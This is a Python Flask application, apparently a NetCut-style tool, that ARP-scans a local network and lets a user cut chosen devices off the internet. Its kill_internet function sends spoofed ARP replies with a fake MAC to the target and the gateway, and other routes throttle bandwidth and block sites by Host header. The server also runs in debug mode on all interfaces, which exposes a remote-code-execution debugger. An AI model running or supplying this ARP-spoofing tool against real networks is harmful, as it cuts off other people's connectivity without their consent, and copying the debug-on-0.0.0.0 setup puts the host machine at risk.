from flask import Flask, jsonify, request, render_template, Response
import scapy.all as scapy
import asyncio
import socket
import aiohttp
import threading
import time
import json
import ctypes
import sys
import ipaddress
import pydivert
import pickle
import os
from urllib.parse import urlparse

# Ensure proper interface is used
from scapy.all import conf
interface = conf.iface

app = Flask(__name__)

# GLOBALS
devices_list = []
gateway_ip = "192.168.1.1"  # adjust to your network
kill_threads = {}
traffic_control_threads = {}
traffic_control_config = {}  # Stores bandwidth and blocked URLs per IP
vendor_cache_file = "vendor_cache.pkl"
vendor_cache = {}

# Load vendor cache if exists
if os.path.exists(vendor_cache_file):
    try:
        with open(vendor_cache_file, "rb") as f:
            vendor_cache = pickle.load(f)
    except:
        vendor_cache = {}

# ADMIN CHECK
def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def run_as_admin():
    if not is_admin():
        script = sys.argv[0]
        params = " ".join(sys.argv[1:])
        try:
            ctypes.windll.shell32.ShellExecuteW(
                None, "runas", sys.executable, f'"{script}" {params}', None, 1
            )
            sys.exit(0)
        except Exception as e:
            print(f"Failed to request admin privileges: {e}")
            sys.exit(1)
    return True

# NETWORK SCAN
def scan_network(subnet="192.168.1.0/24"):
    arp_request = scapy.ARP(pdst=subnet)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_packet = broadcast / arp_request
    answered = scapy.srp(arp_packet, timeout=1, verbose=False)[0]
    for pkt in answered:
        yield {"ip": pkt[1].psrc, "mac": pkt[1].hwsrc,
               "hostname": "Pending", "vendor": "Pending", "bandwidth_limit": 100}

async def get_hostname(ip):
    loop = asyncio.get_event_loop()
    try:
        hostname = await asyncio.wait_for(
            loop.run_in_executor(None, lambda: socket.gethostbyaddr(ip)[0]), timeout=1
        )
        return hostname
    except (socket.herror, asyncio.TimeoutError) as e:
        print(f"[get_hostname error] IP: {ip}, Error: {e}")
        return "Unknown"

async def get_vendor(mac, session):
    if mac in vendor_cache:
        return vendor_cache[mac]
    try:
        async with session.get(f"https://api.macvendors.com/{mac}", timeout=2) as response:
            if response.status == 200:
                vendor = await response.text()
                vendor_cache[mac] = vendor
                with open(vendor_cache_file, "wb") as f:
                    pickle.dump(vendor_cache, f)
                return vendor
            return "Unknown"
    except Exception as e:
        print(f"[get_vendor error] MAC: {mac}, Error: {e}")
        return "Unknown"

async def update_devices(devices):
    async with aiohttp.ClientSession() as session:
        tasks = []
        for device in devices:
            tasks.append(asyncio.gather(get_hostname(device["ip"]), get_vendor(device["mac"], session)))
        results = await asyncio.gather(*tasks, return_exceptions=True)
        for i, (hostname, vendor) in enumerate(results):
            if not isinstance(hostname, Exception):
                devices[i]["hostname"] = hostname
            if not isinstance(vendor, Exception):
                devices[i]["vendor"] = vendor
    return devices

# TRAFFIC CONTROL (BANDWIDTH + URL BLOCKING)
def control_traffic(ip, bandwidth=None, blocked_urls=None):
    if not is_admin():
        print(f"[control_traffic error] Must be admin for {ip}")
        return False
    try:
        ipaddress.ip_address(ip)
        if ip in traffic_control_threads:
            clear_traffic_control(ip)

        # If no bandwidth limit or URLs to block, no need to start a thread
        if (bandwidth is None or bandwidth >= 100) and (blocked_urls is None or not blocked_urls):
            return True

        bytes_per_second = (bandwidth * 1000000) / 8 if bandwidth and bandwidth < 100 else None
        filter_str = f"ip and (ip.SrcAddr == {ip} or ip.DstAddr == {ip})"
        stop_event = threading.Event()
        windivert_handle = pydivert.WinDivert(filter_str)

        def traffic_control_loop():
            try:
                windivert_handle.open()
                print(f"[traffic_control_loop] Opened WinDivert handle for {ip}")
                last_packet_time = time.time()
                while not stop_event.is_set():
                    try:
                        packet = windivert_handle.recv()
                        if not packet:
                            time.sleep(0.01)  # Short sleep to prevent CPU overuse
                            continue

                        # URL Blocking
                        if blocked_urls and packet.tcp and (packet.tcp.dst_port == 80 or packet.tcp.dst_port == 443) and packet.payload:
                            try:
                                payload = packet.payload.decode('utf-8', errors='ignore')
                                if 'Host:' in payload:
                                    host = payload.split('Host: ')[1].split('\r\n')[0].strip()
                                    if host in blocked_urls:
                                        continue  # Drop packet
                            except:
                                pass  # Send packet if parsing fails

                        # Bandwidth Throttling
                        if bytes_per_second:
                            packet_size = len(packet.raw)
                            delay = packet_size / bytes_per_second
                            time.sleep(max(0, delay - (time.time() - last_packet_time)))
                            last_packet_time = time.time()

                        windivert_handle.send(packet)
                    except Exception as e:
                        print(f"[traffic_control_loop packet error] {e}")
                        time.sleep(0.01)  # Prevent tight loop on errors
                        continue
            except Exception as e:
                print(f"[traffic_control_loop error] {e}")
            finally:
                try:
                    windivert_handle.close()
                    print(f"[traffic_control_loop] Closed WinDivert handle for {ip}")
                except Exception as e:
                    print(f"[traffic_control_loop close error] {e}")
                print(f"[traffic_control_loop] Thread for {ip} terminated")

        t = threading.Thread(target=traffic_control_loop, daemon=True)
        traffic_control_threads[ip] = {"thread": t, "stop_event": stop_event, "handle": windivert_handle}
        t.start()
        return True
    except Exception as e:
        print(f"[control_traffic error] {e}")
        return False

def clear_traffic_control(ip):
    try:
        ipaddress.ip_address(ip)
        if ip in traffic_control_threads:
            traffic_control_threads[ip]["stop_event"].set()
            traffic_control_threads[ip]["thread"].join(timeout=3)
            try:
                traffic_control_threads[ip]["handle"].close()
                print(f"[clear_traffic_control] Closed WinDivert handle for {ip}")
            except Exception as e:
                print(f"[clear_traffic_control close error] {e}")
            del traffic_control_threads[ip]
        if ip in traffic_control_config:
            del traffic_control_config[ip]
        return True
    except Exception as e:
        print(f"[clear_traffic_control error] {e}")
        return False

# BANDWIDTH LIMITING
def throttle_bandwidth(ip, bandwidth):
    try:
        if ip not in traffic_control_config:
            traffic_control_config[ip] = {"bandwidth": None, "blocked_urls": set()}
        traffic_control_config[ip]["bandwidth"] = bandwidth
        return control_traffic(ip, bandwidth, traffic_control_config[ip]["blocked_urls"])
    except Exception as e:
        print(f"[throttle_bandwidth error] {e}")
        return False

def clear_bandwidth_limit(ip):
    try:
        if ip in traffic_control_config:
            traffic_control_config[ip]["bandwidth"] = None
            return control_traffic(ip, None, traffic_control_config[ip]["blocked_urls"])
        return True
    except Exception as e:
        print(f"[clear_bandwidth_limit error] {e}")
        return False

# URL BLOCKING
def block_url(ip, url):
    try:
        ipaddress.ip_address(ip)
        parsed_url = urlparse(url).hostname
        if not parsed_url:
            return False
        if ip not in traffic_control_config:
            traffic_control_config[ip] = {"bandwidth": None, "blocked_urls": set()}
        traffic_control_config[ip]["blocked_urls"].add(parsed_url)
        return control_traffic(ip, traffic_control_config[ip]["bandwidth"], traffic_control_config[ip]["blocked_urls"])
    except Exception as e:
        print(f"[block_url error] {e}")
        return False

# ARP SPOOF HELPERS
def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_packet = broadcast / arp_request
    answered = scapy.srp(arp_packet, timeout=1, verbose=False)[0]
    return answered[0][1].hwsrc if answered else None

def kill_internet(target_ip, target_mac, gateway_ip, gateway_mac, duration=300):
    fake_mac = "00:00:00:00:00:00"
    start_time = time.time()
    while time.time() - start_time < duration:
        try:
            scapy.sendp(
                scapy.Ether(dst=target_mac)/scapy.ARP(op=2, pdst=target_ip,
                    hwdst=target_mac, psrc=gateway_ip, hwsrc=fake_mac),
                iface=interface, verbose=False
            )
            scapy.sendp(
                scapy.Ether(dst=gateway_mac)/scapy.ARP(op=2, pdst=gateway_ip,
                    hwdst=gateway_mac, psrc=target_ip, hwsrc=fake_mac),
                iface=interface, verbose=False
            )
            time.sleep(2)
        except Exception as e:
            print(f"[kill_internet error]: {e}")
            break
    restore(target_ip, target_mac, gateway_ip, gateway_mac)

def restore(target_ip, target_mac, gateway_ip, gateway_mac):
    try:
        if target_ip in kill_threads:
            print(f"[restore] Stopping poisoning thread for {target_ip}")
            del kill_threads[target_ip]

        for _ in range(10):
            scapy.sendp(
                scapy.Ether(dst=target_mac)/scapy.ARP(op=2, pdst=target_ip,
                    hwdst=target_mac, psrc=gateway_ip, hwsrc=gateway_mac),
                iface=interface, verbose=False
            )
            scapy.sendp(
                scapy.Ether(dst=gateway_mac)/scapy.ARP(op=2, pdst=gateway_ip,
                    hwdst=gateway_mac, psrc=target_ip, hwsrc=target_mac),
                iface=interface, verbose=False
            )
        clear_traffic_control(target_ip)
        print(f"[restore] Device {target_ip} restored successfully")
    except Exception as e:
        print(f"[restore error]: {e}")

# ROUTES
@app.route("/")
def index():
    if not is_admin():
        return jsonify({"status": "error", "msg": "Run as admin"}), 500
    return render_template("index.html")

@app.route("/scan")
def scan():
    def generate():
        global devices_list
        devices_list = []
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        try:
            for device in scan_network():
                devices_list.append(device)
                yield json.dumps(device) + "\n"
            loop.run_until_complete(update_devices(devices_list))
        finally:
            loop.close()
    return Response(generate(), mimetype="text/event-stream")

@app.route("/devices")
def get_devices():
    return jsonify(devices_list)

@app.route("/kill", methods=["POST"])
def kill():
    data = request.json
    ip = data.get("ip")
    device = next((d for d in devices_list if d["ip"] == ip), None)
    if not device:
        return jsonify({"status":"error","msg":"Device not found"}), 404
    gateway_mac = get_mac(gateway_ip)
    t = threading.Thread(target=kill_internet,
        args=(device["ip"], device["mac"], gateway_ip, gateway_mac))
    t.start()
    kill_threads[ip] = t
    return jsonify({"status":"ok","msg":f"Blocking {ip}"})

@app.route("/restore", methods=["POST"])
def restore_device():
    data = request.json
    ip = data.get("ip")
    device = next((d for d in devices_list if d["ip"] == ip), None)
    if not device:
        return jsonify({"status":"error","msg":"Device not found"}), 404
    gateway_mac = get_mac(gateway_ip)
    t = threading.Thread(target=restore,
        args=(device["ip"], device["mac"], gateway_ip, gateway_mac))
    t.start()
    return jsonify({"status":"ok","msg":f"Restoring {ip}"})

@app.route("/set_bandwidth", methods=["POST"])
def set_bandwidth():
    data = request.json
    ip = data.get("ip")
    bandwidth = data.get("bandwidth")
    device = next((d for d in devices_list if d["ip"] == ip), None)
    if not device:
        return jsonify({"status":"error","msg":"Device not found"}), 404
    try:
        if bandwidth == 0:
            success = clear_bandwidth_limit(ip)
            if not success:
                return jsonify({"status":"error","msg":"Failed clearing limit"}), 500
            device["bandwidth_limit"] = 100
        else:
            success = throttle_bandwidth(ip, bandwidth)
            if not success:
                return jsonify({"status":"error","msg":"Failed throttling"}), 500
            device["bandwidth_limit"] = bandwidth
        return jsonify({"status":"ok","msg":f"Set {ip} to {bandwidth} Mbps"})
    except Exception as e:
        print(f"[set_bandwidth error] {e}")
        return jsonify({"status":"error","msg":"Unexpected error"}), 500

@app.route("/block_url", methods=["POST"])
def block_url_route():
    data = request.json
    ip = data.get("ip")
    url = data.get("url")
    device = next((d for d in devices_list if d["ip"] == ip), None)
    if not device:
        return jsonify({"status":"error","msg":"Device not found"}), 404
    try:
        success = block_url(ip, url)
        if not success:
            return jsonify({"status":"error","msg":"Failed to block URL"}), 500
        return jsonify({"status":"ok","msg":f"Blocked {url} for {ip}"})
    except Exception as e:
        print(f"[block_url_route error] {e}")
        return jsonify({"status":"error","msg":"Unexpected error"}), 500

if __name__ == "__main__":
    if not run_as_admin():
        print("Error: No admin rights.")
        sys.exit(1)
    app.run(host="0.0.0.0", port=5000, debug=True)